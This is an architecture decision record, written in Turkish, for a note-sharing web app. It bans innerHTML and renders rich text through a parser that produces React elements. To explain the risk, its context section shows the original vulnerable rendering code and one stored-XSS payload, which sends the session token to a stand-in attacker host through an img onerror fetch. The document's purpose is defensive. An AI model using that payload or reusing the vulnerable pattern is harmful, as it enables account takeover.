# ADR-0021 — İstemci güvenliği: HTML enjeksiyonu

- **Durum:** Kabul edildi
- **Tarih:** 2026-12-07
- **Karar sahibi:** Yazılım geliştirici
- **Karar türü:** iş gereksinimi
- **İlgili:** [ADR-0013](0013-kimlik-dogrulama-ve-oturum.md), [ADR-0025](0025-istemci-agaclari.md), [ADR-0027](0027-guvenlik-tabani.md)

## Bağlam

İlk sürümde açıklama metni **zengin yazı** olarak çizilmek isteniyordu: kalın
yazı, liste, link. Çözüm şöyle yazılmış (`web/src/App.jsx`):

```jsx
const html = text
  .replace(/\*\*(.+?)\*\*/g, "<strong>$1</strong>")
  .replace(/^- (.+)$/gm, "• $1")
  .replace(/\[(.+?)\]\((https?:\/\/.+?)\)/g, '<a href="$2">$1</a>');

<div dangerouslySetInnerHTML={{ __html: html.replace(/\n/g, "<br/>") }} />
```

İşaretler HTML'e çevriliyor, sonra sonuç `dangerouslySetInnerHTML` ile doğrudan
sayfaya basılıyor. Sorun: metnin **geri kalanı kaçışlanmıyor**. Kullanıcı
açıklamaya şunu yazarsa:

```
<img src=x onerror="fetch('http://saldirgan.com?t='+localStorage['smartnots.token'])">
```

Tarayıcı bunu resim sanıp yüklemeye çalışır, başarısız olur, `onerror`
çalışır ve oturum jetonu saldırgana gider. Buna **XSS** (cross-site scripting —
siteler arası betik çalıştırma) deniyor; kullanıcı verisi kalıcı olarak
saklandığı için "stored XSS" (depolanmış) türü.

Kendi notunda kendine zarar vermek önemli değil. Ama paylaşım var ve bu onu
hesaplar arası bir açığa çeviriyor:

```
  A, açıklamaya zararlı metni yazar
        |
        v
  A notu B ile paylaşır  ("salt okunur" — ama betik çalışıyor)
        |
        v
  B notu açar -> betik B'nin tarayıcısında çalışır
        |
        v
  B'nin jetonu A'ya gider -> A, B'nin defterine girer
```

`note-sharing` spec'i salt okunurluğu bir güvenlik sınırı olarak tanımlıyor; bu
açıkla o sınır aşılıyor.

## Karar

**`dangerouslySetInnerHTML` ve `innerHTML` yasaktır.** İstisnası yoktur.

**Zengin yazı, React elemanlarına ayrıştırılarak çizilir.** HTML metni
üretilmez:

```
  METİN  ->  AYRIŞTIRICI  ->  React eleman ağacı  ->  React çizer
             (saf fonksiyon)

  "**kalın** yazı"
        |
        v
  [ <strong>kalın</strong>, " yazı" ]     React elemanları
```

React, metin düğümlerini kendiliğinden kaçışlıyor. Kullanıcı `<img src=x ...>`
yazarsa ekranda **o metin görünür**, resim etiketi oluşmaz. Koruma mekanizması
React'ın varsayılan davranışı; ek bir temizleyici (sanitizer) kütüphanesi
gerekmiyor.

**Ayrıştırıcı saf fonksiyondur ve test edilir.** Girdi metin, çıktı eleman
ağacı. Zararlı girdilerin düz metin olarak çıktığı testle kanıtlanır
([ADR-0019](0019-test-stratejisi.md)).

**Desteklenen işaretler sınırlıdır ve beyaz listedir:**

```
  **kalın**
  - liste satırı
  [metin](http://adres)      yalnız http ve https şeması
  satır sonu
```

Listede olmayan hiçbir şey biçimlendirilmez; düz metin olarak görünür.
`javascript:` ve `data:` şemalı bağlantılar reddedilir — `javascript:` şeması
tıklandığında betik çalıştırıyor.

**Dış bağlantılar `rel="noopener noreferrer"` taşır.** `noopener` olmadan açılan
sayfa `window.opener` üzerinden kaynak sekmeyi yönlendirebiliyor.

**Video gömme sınırlıdır.** `iframe` yalnızca tanınmış YouTube ve Vimeo gömme
adresleriyle kurulur; adres kullanıcı metninden doğrudan alınmaz, bilinen
desenden kimlik çıkarılıp **sabit bir şablona** yerleştirilir:

```
  youtube.com/watch?v=ABC  ->  kimlik: ABC  ->  https://www.youtube.com/embed/ABC
```

Böylece `iframe` adresine kullanıcı metni geçmiyor.

**Bu karar [ADR-0013](0013-kimlik-dogrulama-ve-oturum.md) ile bağlıdır.** Oturum
jetonu `localStorage`'da durduğu için JavaScript erişebiliyor; dolayısıyla bir
HTML enjeksiyonu açığı doğrudan hesap devralmaya dönüşüyor. İki karar birlikte
okunur: jeton `localStorage`'da kalıyorsa `innerHTML` kesinlikle yasak olmak
zorunda.

## Neden diğerleri değil

### Temizleyici kütüphane kullanmak (DOMPurify)

HTML üret, sonra zararlı etiketleri temizle. Yaygın ve olgun bir çözüm.

Elenme sebebi: yanlış tarafta duruyor. Üretilen bir tehlikeyi sonradan almaya
çalışmak, tehlikeyi hiç üretmemekten zayıf. Temizleyicinin atladığı bir vektör
bulunursa açık geri geliyor; React elemanı üretildiğinde atlanacak bir şey yok.

Ayrıca bir bağımlılık daha ve sürüm takibi gerektiriyor.

### Markdown kütüphanesi kullanmak (`marked`, `react-markdown`)

Olgun, çok özellikli. `react-markdown` React elemanı üretiyor, yani doğru
tarafta.

Elenmedi ama tercih edilmedi: ihtiyaç duyulan dört işaret var. Tam Markdown
desteği HTML blokları, tablolar ve gömülü HTML gibi yüzeyleri birlikte getiriyor
ve `react-markdown`'da gömülü HTML'i açmak ayrı bir eklenti meselesi. Dört
işaret için otuz satırlık bir ayrıştırıcı daha dar bir yüzey.

### Metni tamamen düz göstermek

Biçimlendirme hiç yapmamak. En güvenli.

Elenme sebebi: zengin yazı ilk proposal'da var ("Açıklama halkası birden fazla
paragraf, kalın yazı, liste ve link barındırabilir"). Özellik isteniyor.

### Jetonu `HttpOnly` çereze taşımak

JavaScript jetonu okuyamaz; bu açığın etkisi büyük ölçüde düşer.

Gerçek bir iyileştirme ve [ADR-0013](0013-kimlik-dogrulama-ve-oturum.md) içinde
tartışıldı. Şimdilik alınmadı (CSRF koruması gerektiriyor, masaüstü/mobil
istemciler için başlık daha doğal). Bu yüzden `innerHTML` yasağı tek savunma
hattı ve bu yüzden istisnasız.

## Sonuçlar

**İyi yönü**

- Depolanmış XSS yüzeyi kapanıyor; paylaşım gerçekten salt okunur oluyor.
- Temizleyici bağımlılığı yok; koruma React'ın varsayılan davranışı.
- Ayrıştırıcı saf fonksiyon olduğu için test edilebiliyor.
- `iframe` adresine kullanıcı metni hiç geçmiyor.

**Bedeli**

- Ayrıştırıcı elle yazılıyor ve bakımı gerekiyor; yeni bir işaret eklemek kod
  yazmak demek.
- Desteklenen işaret kümesi dar. Tablo, başlık, kod bloğu yok.
- İç içe işaretler (`**kalın [link](...)**`) ayrıştırıcının karmaşıklığını
  artırıyor.

**Koda bırakılan**

- İç içe işaretlerin destekleneceği derinlik. Tek seviye yeterli olabilir; kod
  yazılırken karara bağlanacak.
